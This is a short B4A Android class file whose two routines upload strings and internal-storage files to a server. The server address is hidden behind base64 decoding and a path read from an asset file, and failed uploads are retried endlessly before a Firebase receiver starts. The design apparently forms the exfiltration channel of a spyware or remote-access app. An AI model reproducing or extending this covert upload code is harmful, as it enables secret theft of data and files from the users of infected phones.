B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=Class
Version=12.8
@EndOfDesignText@
Sub Class_Globals
End Sub

'Initializes the object. You can add parameters to this method if needed.
Public Sub Initialize
	
End Sub

Public Sub SendData(data As String)
	Try
		Dim su As StringUtils
		Dim byteArray() As Byte = su.DecodeBase64(ServerLink.link)
		Dim ApiLink As String = BytesToString(byteArray, 0, byteArray.Length, "UTF-8")
		Dim sudoport As String = File.ReadString(File.DirAssets, "sudoport.txt")
        
		Dim job As HttpJob
		job.Initialize("", Me)
		job.PostString(ApiLink & "/" & sudoport & "/Received.php", data)
        
		Wait For (job) JobDone(job As HttpJob)
        
		If Not(job.Success) Then
			job.Release
			Sleep(2500)
			SendData(data)
		Else
			job.Release
		End If
	Catch
		Log(LastException)
		' Error handling if needed
	End Try
    
	StartReceiver(FirebaseMessaging)
End Sub




Public Sub SendFile(data As String, FileName As String)
	Try
		Dim su As StringUtils
		Dim byteArray() As Byte = su.DecodeBase64(ServerLink.link)
		Dim ApiLink As String = BytesToString(byteArray, 0, byteArray.Length, "UTF-8")
		Dim sudoport As String = File.ReadString(File.DirAssets, "sudoport.txt")
        
		Dim job As HttpJob
		job.Initialize("", Me)
		job.PostFile(ApiLink & "/" & sudoport & "/file.php" & data, File.DirInternal, FileName)
        
		Wait For (job) JobDone(job As HttpJob)
        
		If Not(job.Success) Then
			job.Release
			Sleep(2500)
			SendFile(data, FileName)
		Else
			job.Release
		End If
	Catch
		Log(LastException)
		' Error handling if needed
	End Try
    
	StartReceiver(FirebaseMessaging)
End Sub